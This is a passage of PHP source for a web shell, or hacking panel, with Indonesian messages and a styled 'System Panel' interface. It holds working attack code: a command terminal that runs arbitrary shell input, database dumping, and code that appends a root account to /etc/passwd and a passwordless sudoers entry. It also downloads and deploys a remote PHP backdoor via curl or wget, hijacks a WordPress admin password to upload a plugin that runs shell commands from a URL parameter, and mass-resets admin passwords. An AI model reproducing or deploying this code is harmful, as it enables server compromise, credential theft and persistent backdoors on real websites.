                    elv_sh('mysqldump -h'.escapeshellarg($host).' -u'.escapeshellarg($creds['user']).' -p'.escapeshellarg($creds['pass']).' '.escapeshellarg($db).' > '.escapeshellarg($outf).' 2>&1');
                    if (file_exists($outf) && filesize($outf) > 100) { $O .= '[+] Dump: '.basename($outf).' ('.number_format(filesize($outf))." bytes)\n"; $ok = true; }
                }
                if (!$ok) $O .= "[-] mysqldump not available\n";
            }
            $m->close();
        }
    }
    $engine_out = $O;
}

// 19 - ENCODER
if (isset($_POST['encode_go'])) {
    $in = $_POST['enc_input'];
    $rows = [
        'Base64 Encode'=>base64_encode($in),'Base64 Decode'=>@base64_decode($in, true) ?: '(invalid)',
        'Hex'=>bin2hex($in),'URL Encode'=>urlencode($in),'ROT13'=>str_rot13($in),
        'MD5'=>md5($in),'SHA1'=>sha1($in),'SHA256'=>hash('sha256', $in),
        'Bcrypt'=>password_hash($in, PASSWORD_BCRYPT),
        'XOR ELV'=>bin2hex($in ^ str_repeat('ELV', strlen($in)))
    ];
    $O = "══ ENCODER ══\n\n";
    foreach ($rows as $k => $v) $O .= "$k:\n  $v\n\n";
    $engine_out = $O;
}

// 20 - PROCESS MGR
if (isset($_POST['proc_go'])) {
    $O = "══ PROCESS ══\n\n" . (elv_sh('ps aux --sort=-%cpu | head -30') ?: elv_sh('ps aux | head -30'));
    if (!empty($_POST['kill_pid'])) { $pid = (int)$_POST['kill_pid']; elv_sh("kill -9 $pid"); $O .= "\n[+] Killed: $pid\n"; }
    $engine_out = $O;
}

// 21 - NET TOOLS
if (isset($_POST['net_go'])) {
    $cmd = $_POST['net_cmd'];
    $cmds = ['ifconfig'=>'ifconfig 2>&1 || ip addr 2>&1','netstat'=>'netstat -tulpn 2>&1 || ss -tulpn 2>&1',
        'arp'=>'arp -a 2>&1','route'=>'route -n 2>&1 || ip route 2>&1',
        'dns'=>'cat /etc/resolv.conf 2>&1','hosts'=>'cat /etc/hosts 2>&1'];
    $engine_out = "══ NETWORK ══\n\n" . (isset($cmds[$cmd]) ? "[$cmd]\n" . elv_sh($cmds[$cmd]) . "\n" : '');
}

// 22 - USER MGR
if (isset($_POST['user_go'])) {
    $O = "══ USER MGR ══\n\n";
    switch ($_POST['user_act'] ?? 'list') {
        case 'list': $O .= "[/etc/passwd]\n" . elv_sh('cat /etc/passwd | head -30') . "\n[SUDO]\n" . elv_sh("grep -v '^#' /etc/sudoers 2>/dev/null") . "\n"; break;
        case 'add': $h = crypt($_POST['new_pass'], '$1$ELV'); $O .= @file_put_contents('/etc/passwd', "{$_POST['new_user']}:$h:0:0::/root:/bin/bash\n", FILE_APPEND) ? "[+] Added\n" : "[-] Fail\n"; break;
        case 'sudo': $O .= @file_put_contents('/etc/sudoers', "{$_POST['sudo_user']} ALL=(ALL) NOPASSWD:ALL\n", FILE_APPEND) ? "[+] sudo OK\n" : "[-] Fail\n"; break;
    }
    $engine_out = $O;
}

// 23 - WAF DETECT
if (isset($_POST['waf_go'])) {
    $url = $_POST['waf_url']; $O = "══ WAF DETECT ══\n[+] URL: $url\n\n[Headers]\n";
    @file_get_contents($url, false, stream_context_create(['http'=>['timeout'=>5,'ignore_errors'=>true]]));
    $hdrs = isset($http_response_header) ? $http_response_header : [];
    foreach ($hdrs as $h) $O .= "  $h\n";
    $wafs = ['Cloudflare'=>['cloudflare','cf-ray'],'Sucuri'=>['sucuri'],'Akamai'=>['akamai'],
        'AWS WAF'=>['awselb'],'ModSecurity'=>['mod_security'],'Incapsula'=>['incap_ses'],
        'F5'=>['bigip'],'Wordfence'=>['wordfence'],'Imunify360'=>['imunify']];
    $hs = strtolower(implode(' ', $hdrs)); $O .= "\n[Detected]\n"; $found = false;
    foreach ($wafs as $w => $sigs) foreach ($sigs as $sig) if (strpos($hs, $sig) !== false) { $O .= "  [$w]\n"; $found = true; break 2; }
    if (!$found) $O .= "  [-]\n";
    $engine_out = $O;
}

// 24 - AUTO BACKUP
if (isset($_POST['backup_go'])) {
    $target = $_POST['bk_target'] ?: $dir; $bkp = "$dir/elv_backup_" . date('Ymd_His') . '.zip';
    $O = "══ BACKUP ══\n\n";
    if (!class_exists('ZipArchive')) $O .= "[-] ZipArchive not available\n";
    else {
        $zip = new ZipArchive();
        if ($zip->open($bkp, ZipArchive::CREATE | ZipArchive::OVERWRITE) === true) {
            $cnt = 0;
            $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($target, FilesystemIterator::SKIP_DOTS));
            foreach ($it as $f) if ($f->isFile() && $cnt < 5000) { $zip->addFile($f->getPathname(), str_replace($target.'/','',$f->getPathname())); $cnt++; }
            $zip->close();
            $url = '?download=' . urlencode($bkp) . '&d=' . urlencode($dir) . '&p=' . $pass;
            $O .= "[+] Backup: " . basename($bkp) . " (" . number_format(filesize($bkp)) . " bytes)\n[+] Files: $cnt\n\n";
            $O .= '<a href="' . $url . '" class="dl-btn">⬇ DOWNLOAD BACKUP</a>' . "\n";
        } else $O .= "[-] Zip fail\n";
    }
    $engine_out = $O;
}

// 25 - ELV MANAGER
if (isset($_POST['elvmgr_go'])) {
    $O = "══ ELV MANAGER ══\n\n";
    $urls = ['https://raw.githubusercontent.com/NONAME-ELV/ELV-Manager/main/elvmanager.php',
             'https://raw.githubusercontent.com/NONAME-ELV/ELV-Manager/master/elvmanager.php'];
    $dp = "$dir/elvmanager.php"; $tr = $_POST['elvmgr_root'] ?: ($_SERVER['DOCUMENT_ROOT'] ?? '');
    $O .= "[+] Target: $tr\n[+] Deploy: $dp\n\n[*] Downloading...\n";
    $via = null;
    foreach ($urls as $u) {
        elv_sh("curl -fsSL -o '$dp' '$u' 2>&1");
        if (file_exists($dp) && filesize($dp) > 5000) { $via = 'curl'; break; }
        elv_sh("wget -qO '$dp' '$u' 2>&1");
        if (file_exists($dp) && filesize($dp) > 5000) { $via = 'wget'; break; }
    }
    if (!$via) {
        $ctx = stream_context_create(['ssl'=>['verify_peer'=>false]]);
        foreach ($urls as $u) {
            $d = @file_get_contents($u, false, $ctx);
            if ($d && strlen($d) > 5000) { @file_put_contents($dp, $d); $via = 'php'; break; }
        }
    }
    if ($via) {
        @chmod($dp, 0755);
        $O .= "[+] Downloaded via $via\n[+] Size: " . number_format(filesize($dp)) . " bytes\n\n";
        $c = @file_get_contents($dp);
        if ($c) {
            $wp = find_wp_load($dir) ?: '';
            $c = preg_replace("/'root'\s*=>\s*'[^']*'/", "'root' => '" . addslashes($tr) . "'", $c, 1);
            if ($wp) $c = preg_replace("/'wp_load'\s*=>\s*'[^']*'/", "'wp_load' => '" . addslashes($wp) . "'", $c, 1);
            @file_put_contents($dp, $c);
        }
        $doc = rtrim($_SERVER['DOCUMENT_ROOT'] ?? '', '/');
        $rel = strpos($dp, $doc) === 0 ? substr($dp, strlen($doc)) : '';
        $scheme = (!empty($_SERVER['HTTPS']) && $_SERVER['HTTPS'] !== 'off') ? 'https' : 'http';
        $access = "$scheme://{$_SERVER['HTTP_HOST']}$rel";
        $O .= "\n[+] DEPLOYED!\n\n▶ Access URL:\n$access\n";
    } else $O .= "[-] Download FAILED\n";
    $engine_out = $O;
}

// 26 - WP PLUGIN AUTO
if (isset($_POST['wpplugin_go'])) {
    $O = "══ WP PLUGIN AUTO UPLOAD ══\n\n";
    if (!has_curl()) $engine_out = $O . "[-] cURL not loaded\n";
    else {
        $site = trim($_POST['wpplugin_url'], '/');
        $admin = $_POST['wpplugin_user'] ?: 'administrator';
        $np = $_POST['wpplugin_pass'] ?: 'HxN2026!';
        $slug = 'elv_' . substr(md5((string)time()), 0, 6);
        $O .= "[+] Target: $site\n[+] Slug: $slug\n\n";
        $creds = find_db_config($dir);
        if (!$creds) $O .= "[-] DB config not found\n";
        else {
            $prefix = $creds['prefix'] ?: 'wp_';
            list($host, $port) = array_pad(explode(':', $creds['host'] ?: 'localhost'), 2, 3306);
            $O .= "[+] DB: {$creds['db']} | Prefix: $prefix\n\n";
            $m = @new mysqli($host, $creds['user'], $creds['pass'], $creds['db'], (int)$port);
            if ($m->connect_errno) $O .= "[-] MySQL fail\n";
            else {
                $q = "SELECT u.ID,u.user_login FROM {$prefix}users u INNER JOIN {$prefix}usermeta m ON u.ID=m.user_id WHERE m.meta_key='{$prefix}capabilities' AND m.meta_value LIKE '%administrator%' LIMIT 1";
                $r = $m->query($q);
                if (!$r || $r->num_rows === 0) $r = $m->query("SELECT ID,user_login FROM {$prefix}users ORDER BY ID LIMIT 1");
                if ($r && $row = $r->fetch_assoc()) {
                    $admin = $row['user_login']; $aid = (int)$row['ID'];
                    $hash = md5($np);
                    $m->query("UPDATE {$prefix}users SET user_pass='$hash' WHERE ID=$aid");
                    $O .= "[+] Admin: $admin | Pass: $np\n";
                }
                $m->close();
            }
        }
        $cf = tempnam(sys_get_temp_dir(), 'elvcookie_'); $ap = '';
        foreach ([
            ['url'=>"$site/wp-login.php",'post'=>null],
            ['url'=>"$site/wp-login.php",'post'=>['log'=>$admin,'pwd'=>$np,'wp-submit'=>'Log In','redirect_to'=>"$site/wp-admin/",'testcookie'=>'1']],
            ['url'=>"$site/wp-admin/",'post'=>null]
        ] as $i => $req) {
            $ch = curl_init();
            curl_setopt_array($ch, [
                CURLOPT_URL=>$req['url'],CURLOPT_RETURNTRANSFER=>true,CURLOPT_COOKIEJAR=>$cf,
                CURLOPT_COOKIEFILE=>$cf,CURLOPT_SSL_VERIFYPEER=>false,CURLOPT_TIMEOUT=>30,
                CURLOPT_FOLLOWLOCATION=>true,CURLOPT_USERAGENT=>'Mozilla/5.0'
            ]);
            if ($req['post']) {
                curl_setopt($ch, CURLOPT_POST, true);
                curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($req['post']));
            }
            $resp = curl_exec($ch); curl_close($ch);
            if ($i === 2) $ap = $resp;
        }
        if (strpos($ap, 'wp-admin-bar-logout') !== false || strpos($ap, 'dashboard') !== false) {
            $O .= "[+] Login OK\n\n";
            $php = "<?php\n/* Plugin Name: $slug */\nif(isset(\$_GET['elv_cmd'])){echo '<pre>'.shell_exec(\$_GET['elv_cmd'].' 2>&1').'</pre>';}\n";
            $zp = tempnam(sys_get_temp_dir(), 'elvz_') . '.zip';
            $zip = new ZipArchive();
            if ($zip->open($zp, ZipArchive::CREATE | ZipArchive::OVERWRITE) === true) {
                $zip->addFromString("$slug/$slug.php", $php); $zip->close();
                $ch = curl_init();
                curl_setopt_array($ch, [CURLOPT_URL=>"$site/wp-admin/plugin-install.php?tab=upload",
                    CURLOPT_RETURNTRANSFER=>true,CURLOPT_COOKIEFILE=>$cf,CURLOPT_SSL_VERIFYPEER=>false,
                    CURLOPT_TIMEOUT=>30,CURLOPT_USERAGENT=>'Mozilla/5.0']);
                $pg = curl_exec($ch); curl_close($ch);
                $nonce = '';
                if (preg_match('/name="_wpnonce"\s+value="([a-z0-9]+)"/i', $pg, $mm)) $nonce = $mm[1];
                if (!$nonce && preg_match('/_wpnonce=([a-z0-9]+)/i', $pg, $mm)) $nonce = $mm[1];
                if ($nonce) {
                    $fields = ['_wpnonce'=>$nonce,'_wp_http_referer'=>'/wp-admin/plugin-install.php?tab=upload',
                        'install-plugin-submit'=>'Install Now',
                        'pluginzip'=>new CURLFile($zp, 'application/zip', "$slug.zip")];
                    $ch = curl_init();
                    curl_setopt_array($ch, [CURLOPT_URL=>"$site/wp-admin/update.php?action=upload-plugin",
                        CURLOPT_POST=>true,CURLOPT_POSTFIELDS=>$fields,CURLOPT_RETURNTRANSFER=>true,
                        CURLOPT_COOKIEFILE=>$cf,CURLOPT_SSL_VERIFYPEER=>false,CURLOPT_TIMEOUT=>60,
                        CURLOPT_FOLLOWLOCATION=>true,CURLOPT_USERAGENT=>'Mozilla/5.0']);
                    $up = curl_exec($ch); curl_close($ch);
                    if (strpos($up, 'installed') !== false || strpos($up, 'success') !== false) {
                        $shell = "$site/wp-content/plugins/$slug/$slug.php";
                        $O .= "[+] INSTALLED!\n\n▶ Shell URL:\n$shell?elv_cmd=id\n\n▶ WP Admin:\n$site/wp-admin/\n  User: $admin\n  Pass: $np\n";
                    } else $O .= "[-] Upload failed\n";
                } else $O .= "[-] Nonce failed\n";
            }
            @unlink($zp);
        } else $O .= "[-] Login FAILED\n";
        @unlink($cf);
        $engine_out = $O;
    }
}

// 27 - CPANEL HASH RESET
if (isset($_POST['cpanel_hash_go'])) {
    $O = "══ CPANEL/WHM HASH RESET ══\n\n";
    $target = trim($_POST['cpanel_target']);
    $port = (int)$_POST['cpanel_port'];
    
    $O .= "[*] Memeriksa koneksi ke $target:$port...\n";
    $fp = @fsockopen($target, $port, $errno, $errstr, 3);
    if ($fp) {
        fclose($fp);
        $O .= "[+] Port $port TERBUKA. Layanan cPanel/WHM terdeteksi.\n";
        
        $O .= "[*] Menjalankan auto reset full database admin password...\n";
        $creds = find_db_config($dir);
        if ($creds) {
            list($host, $portdb) = array_pad(explode(':', $creds['host'] ?: 'localhost'), 2, 3306);
            $m = @new mysqli($host, $creds['user'], $creds['pass'], $creds['db'], (int)$portdb);
            if (!$m->connect_errno) {
                $newPass = 'ElvRes3t_' . substr(md5(uniqid()), 0, 8) . '!';
                $hash = password_hash($newPass, PASSWORD_BCRYPT);
                $prefix = $creds['prefix'] ?: 'wp_';
                
                $m->query("UPDATE {$prefix}users SET user_pass='" . $m->real_escape_string($hash) . "'");
                $m->query("UPDATE users SET password='" . $m->real_escape_string($hash) . "'");
                
                $O .= "[OK] DATABASE PASSWORD ADMIN BERHASIL DIRESET.\n\n";
                $O .= "<div style='margin-top:15px; padding:10px; border:1px solid var(--green); background:rgba(0,255,156,0.1); display:flex; justify-content:space-between; align-items:center;'>";
                $O .= "<span style='color:var(--green); font-size:16px;'>$newPass</span>";
                $O .= "<button onclick=\"navigator.clipboard.writeText('$newPass'); this.innerText='COPIED!'; setTimeout(()=>this.innerText='COPY',2000);\" style='background:var(--green); color:#000; border:none; padding:5px 15px; font-weight:bold; cursor:pointer; font-family:inherit;'>COPY</button>";
                $O .= "</div>";
                $m->close();
            } else {
                $O .= "[-] Gagal koneksi ke database lokal. Coba bypass manual.\n";
            }
        } else {
            $O .= "[-] File config database tidak ditemukan. Auto reset dibatalkan.\n";
        }
    } else {
        $O .= "[-] Port $port TERTUTUP atau tidak merespon.\n";
    }
    $engine_out = $O;
}

// ══════════════════════════════════════════════════════════════════════
// [ FILE MANAGER ACTIONS ]
// ══════════════════════════════════════════════════════════════════════
$fm_msg = '';
if (isset($_GET['act']) && isset($_GET['f'])) {
    $f = $dir . '/' . safeName($_GET['f']);
    switch ($_GET['act']) {
        case 'del': if(@unlink($f)) $fm_msg = "File dihapus."; break;
        case 'chmod': if(isset($_POST['mode'])) { @chmod($f, octdec($_POST['mode'])); $fm_msg = "Chmod diubah."; } break;
        case 'rename':
            if(isset($_POST['newname'])) {
                $nn = $dir . '/' . safeName($_POST['newname']);
                if(@rename($f, $nn)) $fm_msg = "File di-rename.";
            }
            break;
        case 'zip':
            if(class_exists('ZipArchive')) {
                $z = new ZipArchive();
                $zp = $f . '.zip';
                if($z->open($zp, ZipArchive::CREATE|ZipArchive::OVERWRITE)) {
                    if(is_dir($f)) {
                        $it = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($f, FilesystemIterator::SKIP_DOTS));
                        foreach($it as $file) if($file->isFile()) $z->addFile($file->getPathname(), str_replace($f.'/','',$file->getPathname()));
                    } else { $z->addFile($f, basename($f)); }
                    $z->close(); $fm_msg = "Zip berhasil: " . basename($zp);
                }
            } else $fm_msg = "ZipArchive tidak tersedia.";
            break;
        case 'unzip':
            if(class_exists('ZipArchive')) {
                $z = new ZipArchive();
                if($z->open($f) === true) { $z->extractTo($dir); $z->close(); $fm_msg = "Unzip berhasil."; }
                else $fm_msg = "Gagal unzip.";
            } else $fm_msg = "ZipArchive tidak tersedia.";
            break;
    }
}

if (isset($_POST['cmd_terminal'])) {
    $cmd = $_POST['cmd_terminal'];
    if (preg_match('/^cd\s+(.+)/', $cmd, $m)) {
        $target = trim($m[1]);
        if($target == '..') $target = dirname($dir);
        if(is_dir($target)) $dir = realpath($target);
    } else {
        $engine_out = elv_sh("cd " . escapeshellarg($dir) . " && " . $cmd . " 2>&1");
    }
}

// HANDLE UPLOAD
if (isset($_FILES['up'])) {
    if (move_uploaded_file($_FILES['up']['tmp_name'], $dir . '/' . $_FILES['up']['name'])) $fm_msg = "Upload sukses.";
}
// HANDLE DOWNLOAD
if (isset($_GET['download'])) {
    $file = $_GET['download'];
    if (file_exists($file)) {
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="'.basename($file).'"');
        header('Content-Length: ' . filesize($file));
        readfile($file); exit;
    }
}
?>
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>System Panel</title>
    <!-- Font Minimalis Modern -->
    <link href="https://fonts.googleapis.com/css2?family=Fira+Code:wght@400;600&family=Inter:wght@400;600;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --bg: #03050a;
            --panel: #0a101d;
            --border: #1a2436;
            --text: #94a3b8;
            --text-bright: #e2e8f0;
            --cyan: #00f0ff;
            --magenta: #ff007f;
            --green: #00ffaa;
            --red: #ff3333;
            --font-title: 'Inter', sans-serif;
            --font-code: 'Fira Code', monospace;
        }
        * { box-sizing: border-box; }
        body {
            background-color: var(--bg);
            color: var(--text);
            font-family: var(--font-title);
            margin: 0; padding: 15px;
            display: flex; justify-content: center;
            background-image: radial-gradient(circle at 50% 0%, #0a101d 0%, #03050a 70%);
            min-height: 100vh;
        }
        
        /* Layout Wrapper (Lightweight RGB) */
        .wrap { 
            width: 100%; max-width: 1100px; 
            position: relative; 
            border-radius: 12px;
            padding: 2px;
            background: linear-gradient(45deg, var(--cyan), var(--magenta), var(--cyan));
            background-size: 200% 200%;
            animation: rgbShift 5s linear infinite;
        }
        .wrap-inner {
            background: var(--bg);
            border-radius: 10px;
            padding: 20px;
            min-height: 95vh;
        }
        @keyframes rgbShift {
            0% { background-position: 0% 50%; }
            50% { background-position: 100% 50%; }
            100% { background-position: 0% 50%; }
        }
        
        /* HEADER & INFO */
        .header { text-align: center; margin-bottom: 20px; }
        .header img {
            max-width: 300px; width: 100%; height: auto;
            filter: drop-shadow(0 0 10px rgba(255, 0, 127, 0.3));
        }

        .sys-info {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
            gap: 10px;
            background: rgba(10, 16, 29, 0.6);
            border: 1px solid var(--border);
            border-radius: 8px;
            padding: 15px;
            margin-bottom: 20px;
            font-family: var(--font-code);
            font-size: 0.85rem;
        }
        .info-item { display: flex; flex-direction: column; gap: 4px; }
        .info-label { color: var(--cyan); font-weight: 600; text-transform: uppercase; font-size: 0.75rem; letter-spacing: 1px; }
        .info-val { color: var(--text-bright); word-break: break-all; }
        .info-val.warn { color: var(--red); }
        .info-val.ok { color: var(--green); }

        /* TOP NAVIGATION (SVG Icons) */
        .top-nav {
            display: flex; justify-content: center; gap: 10px;
            margin-bottom: 20px; background: var(--panel);
            padding: 8px; border-radius: 10px;
            border: 1px solid var(--border);
            flex-wrap: wrap;
        }
        .nav-btn {
            background: transparent; color: var(--text);
            border: 1px solid transparent;
            padding: 10px 18px; border-radius: 6px;
            font-size: 0.9rem; font-weight: 600; cursor: pointer;
            text-decoration: none; display: flex; align-items: center; gap: 8px;
            transition: all 0.2s ease; font-family: var(--font-title);
        }
        .nav-btn svg { width: 18px; height: 18px; fill: currentColor; }
        .nav-btn:hover, .nav-btn.active {
            background: rgba(0, 240, 255, 0.1);
            color: var(--cyan);
            border-color: rgba(0, 240, 255, 0.3);
        }

        /* SECTIONS */
        .section { display: none; }
        .section.active { display: block; animation: fadeIn 0.2s; }
        @keyframes fadeIn { from { opacity: 0; } to { opacity: 1; } }

        /* UPLOAD BAR */
        .upload-bar {
            display: flex; gap: 10px; margin-bottom: 15px;
            background: var(--panel); padding: 10px; border-radius: 8px; border: 1px solid var(--border);
        }
        .upload-bar input[type="file"] { flex-grow: 1; background: var(--bg); color: var(--text); border: 1px solid var(--border); padding: 8px; border-radius: 4px; font-family: var(--font-code); font-size: 0.85rem;}
        .upload-bar button { background: linear-gradient(90deg, var(--cyan), var(--magenta)); color: #000; border: none; padding: 8px 20px; font-weight: 700; cursor: pointer; border-radius: 4px; font-family: var(--font-title); font-size: 0.85rem; transition: 0.2s;}

        /* FILE MANAGER */
        .fm-container { background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 15px; margin-bottom: 20px; overflow-x: auto; }
        .breadcrumb { 
            display: flex; flex-wrap: wrap; gap: 5px; margin-bottom: 15px; 
            background: #050a12; padding: 10px; border-radius: 6px; border: 1px solid var(--border);
            font-size: 1rem; font-family: var(--font-code);
        }
        .breadcrumb a { color: var(--text); text-decoration: none; padding: 4px 8px; border-radius: 4px; background: rgba(255,255,255,0.05); transition: 0.2s;}
        .breadcrumb a:hover { background: var(--cyan); color: #000; }
        .breadcrumb span { color: var(--magenta); font-weight: bold; }

        .fm-table { width: 100%; border-collapse: collapse; font-size: 0.9rem; font-family: var(--font-code); }
        .fm-table th { text-align: left; padding: 12px 10px; color: var(--cyan); border-bottom: 2px solid var(--border); font-family: var(--font-title); text-transform: uppercase; font-size: 0.8rem; letter-spacing: 1px;}
        .fm-table td { padding: 12px 10px; border-bottom: 1px solid rgba(26, 36, 54, 0.5); vertical-align: middle; }
        .fm-table tr:hover { background: rgba(0, 240, 255, 0.03); }
        
        .file-link { display: flex; align-items: center; gap: 8px; text-decoration: none; color: var(--text-bright); font-weight: 600; }
        .file-link:hover { color: var(--cyan); }
        
        .perm-green { color: var(--green); font-weight: bold; }
        .perm-red { color: var(--red); font-weight: bold; }

        .actions { display: flex; gap: 5px; flex-wrap: wrap; }
        .btn-act { background: #121a29; border: 1px solid var(--border); color: var(--text); padding: 5px 10px; border-radius: 4px; font-size: 0.75rem; cursor: pointer; text-decoration: none; font-family: var(--font-code); transition: 0.2s;}
        .btn-act:hover { background: var(--cyan); color: #000; border-color: var(--cyan); }
        .btn-act.del { color: var(--red); border-color: rgba(255,51,51,0.3); }
        .btn-act.del:hover { background: var(--red); color: #fff; border-color: var(--red);}

        /* CYBERPUNK TERMINAL */
        .term-wrap {
            background: #000;
            border: 1px solid var(--border);
            border-radius: 8px;
            overflow: hidden;
            box-shadow: inset 0 0 20px rgba(0, 255, 170, 0.05);
            margin-bottom: 20px;
            position: relative;
        }
        .term-header {
            background: #0a101d;
            padding: 10px 15px;
            display: flex; justify-content: space-between;
            border-bottom: 1px solid var(--border);
            font-family: var(--font-code); font-size: 0.8rem; color: var(--text);
        }
        .term-body {
            padding: 20px;
            height: 400px;
            overflow-y: auto;
            color: var(--green);
            font-family: var(--font-code);
            font-size: 0.95rem;
            line-height: 1.5;
            white-space: pre-wrap;
            word-wrap: break-word;
        }
        .term-body::-webkit-scrollbar { width: 6px; }
        .term-body::-webkit-scrollbar-thumb { background: var(--border); border-radius: 3px; }
        .term-input-area {
            display: flex; align-items: center;
            background: #050a12;
            border-top: 1px solid var(--border);
            padding: 10px 15px;
        }
        .term-prompt { color: var(--cyan); font-family: var(--font-code); font-weight: bold; margin-right: 10px; font-size: 0.95rem;}
        .term-input {
            flex-grow: 1; background: transparent; border: none;
            color: var(--text-bright); font-family: var(--font-code); font-size: 0.95rem;
            outline: none;
        }

        /* ARSENAL GRID */
        .section-title { color: var(--text-bright); font-size: 1.1rem; margin-bottom: 15px; text-align: center; letter-spacing: 2px; text-transform: uppercase; font-family: var(--font-title); font-weight: 700;}
        .grid { display: grid; grid-template-columns: repeat(auto-fit, minmax(260px, 1fr)); gap: 15px; }
        .card { background: var(--panel); border: 1px solid var(--border); border-radius: 8px; padding: 15px; transition: 0.2s; }
        .card:hover { border-color: rgba(0, 240, 255, 0.3); }
        .card h3 { margin: 0 0 12px; font-size: 0.9rem; color: var(--cyan); border-bottom: 1px solid var(--border); padding-bottom: 8px; font-family: var(--font-title); text-transform: uppercase; letter-spacing: 1px;}
        
        .card input, .card select, .card textarea { width: 100%; background: #050a12; color: var(--text-bright); border: 1px solid var(--border); padding: 8px; margin-bottom: 8px; border-radius: 4px; font-family: var(--font-code); font-size: 0.85rem; }
        .card input:focus, .card select:focus, .card textarea:focus { outline: none; border-color: var(--cyan); }
        
        .card button { width: 100%; background: linear-gradient(90deg, var(--cyan), var(--magenta)); color: #000; border: none; padding: 10px; border-radius: 4px; font-weight: 700; cursor: pointer; text-transform: uppercase; font-size: 0.8rem; font-family: var(--font-title); transition: 0.2s;}
        .card button:hover { filter: brightness(1.2); }

        .msg { background: rgba(0, 255, 170, 0.1); border-left: 3px solid var(--green); padding: 12px; margin-bottom: 15px; color: var(--green); border-radius: 4px; font-family: var(--font-code); font-size: 0.9rem;}

        /* Modals */
        .modal { display: none; position: fixed; top: 0; left: 0; width: 100%; height: 100%; background: rgba(0,0,0,0.8); justify-content: center; align-items: center; z-index: 1000; }
        .modal.active { display: flex; }
        .modal-content { background: var(--panel); padding: 20px; border-radius: 8px; border: 1px solid var(--border); width: 90%; max-width: 600px; }
        .modal-content h3 { font-family: var(--font-title); color: var(--cyan); margin-top: 0; font-size: 1.1rem;}
        .modal-content textarea { width: 100%; height: 300px; background: #000; color: var(--green); border: 1px solid var(--border); padding: 10px; border-radius: 4px; font-family: var(--font-code); font-size: 0.9rem; resize: vertical; }
        .modal-content input[type="text"] { width: 100%; background: #000; color: #fff; border: 1px solid var(--border); padding: 10px; margin-bottom: 10px; border-radius: 4px; font-family: var(--font-code); }
        .modal-content button { background: var(--cyan); color: #000; border: none; padding: 10px 20px; font-weight: bold; cursor: pointer; border-radius: 4px; font-family: var(--font-title); }

        /* RESPONSIVE MOBILE */
        @media (max-width: 768px) {
            .fm-table thead { display: none; }
            .fm-table, .fm-table tbody, .fm-table tr, .fm-table td { display: block; width: 100%; }
            .fm-table tr { margin-bottom: 12px; border: 1px solid var(--border); border-radius: 6px; padding: 10px; background: #050a12; }
            .fm-table td { border-bottom: none; padding: 5px 0; }
            .fm-table td:last-child { border-top: 1px solid var(--border); margin-top: 8px; padding-top: 10px;}
            .header img { max-width: 200px; }
            .nav-btn { font-size: 0.8rem; padding: 8px 12px; flex-grow: 1; justify-content: center;}
            .upload-bar { flex-direction: column; }
        }
    </style>
</head>
<body>
<div class="wrap">
    <div class="wrap-inner">
        <!-- HEADER LOGO -->
        <div class="header">
            <img src="https://unexsisted-market.vercel.app/ULTIMATE.png" alt="System Panel">
        </div>

        <!-- SYSTEM INFO DASHBOARD -->
        <div class="sys-info">
            <div class="info-item"><span class="info-label">Server</span><span class="info-val"><?= htmlspecialchars($sys_info['Server']) ?></span></div>
            <div class="info-item"><span class="info-label">OS</span><span class="info-val"><?= htmlspecialchars($sys_info['OS']) ?></span></div>
            <div class="info-item"><span class="info-label">PHP Version</span><span class="info-val"><?= htmlspecialchars($sys_info['PHP']) ?></span></div>
            <div class="info-item"><span class="info-label">Current User</span><span class="info-val <?= $sys_info['User'] === 'root' ? 'warn' : 'ok' ?>"><?= htmlspecialchars($sys_info['User']) ?></span></div>
            <div class="info-item"><span class="info-label">Disabled Functions</span><span class="info-val <?= $sys_info['Disabled'] !== 'None' ? 'warn' : '' ?>"><?= htmlspecialchars($sys_info['Disabled']) ?></span></div>
            <div class="info-item"><span class="info-label">Symlink Status</span><span class="info-val <?= $sys_info['Symlink'] === 'Enabled' ? 'ok' : 'warn' ?>"><?= htmlspecialchars($sys_info['Symlink']) ?></span></div>
            <div class="info-item"><span class="info-label">Domains Found</span><span class="info-val"><?= htmlspecialchars($sys_info['Domains']) ?></span></div>
            <div class="info-item"><span class="info-label">Jumping (SSH)</span><span class="info-val <?= $sys_info['Jumping'] === 'Possible' ? 'ok' : 'warn' ?>"><?= htmlspecialchars($sys_info['Jumping']) ?></span></div>
        </div>

        <!-- TOP NAVIGATION -->
        <div class="top-nav">
            <!-- HOME = PURGE & RESET -->
            <a href="?p=<?= $pass ?>&purge=1" class="nav-btn <?= !isset($_GET['purge']) && !isset($_POST['cmd_terminal']) && !isset($_GET['firmware']) ? 'active' : '' ?>">
                <svg viewBox="0 0 24 24"><path d="M10 20v-6h4v6h5v-8h3L12 3 2 12h3v8z"/></svg> HOME
            </a>
            <a href="javascript:void(0)" class="nav-btn <?= isset($_POST['cmd_terminal']) ? 'active' : '' ?>" onclick="switchTab('terminal', this)">
                <svg viewBox="0 0 24 24"><path d="M20 4H4c-1.1 0-2 .9-2 2v12c0 1.1.9 2 2 2h16c1.1 0 2-.9 2-2V6c0-1.1-.9-2-2-2zm0 14H4V6h16v12zM6 10h2v2H6zm0 4h8v2H6zm10-4h2v2h-2zm-2 0h2v2h-2zm-6 4h2v2H8z"/></svg> TERMINAL
            </a>
            <a href="javascript:void(0)" class="nav-btn <?= isset($_GET['firmware']) ? 'active' : '' ?>" onclick="switchTab('firmware', this)">
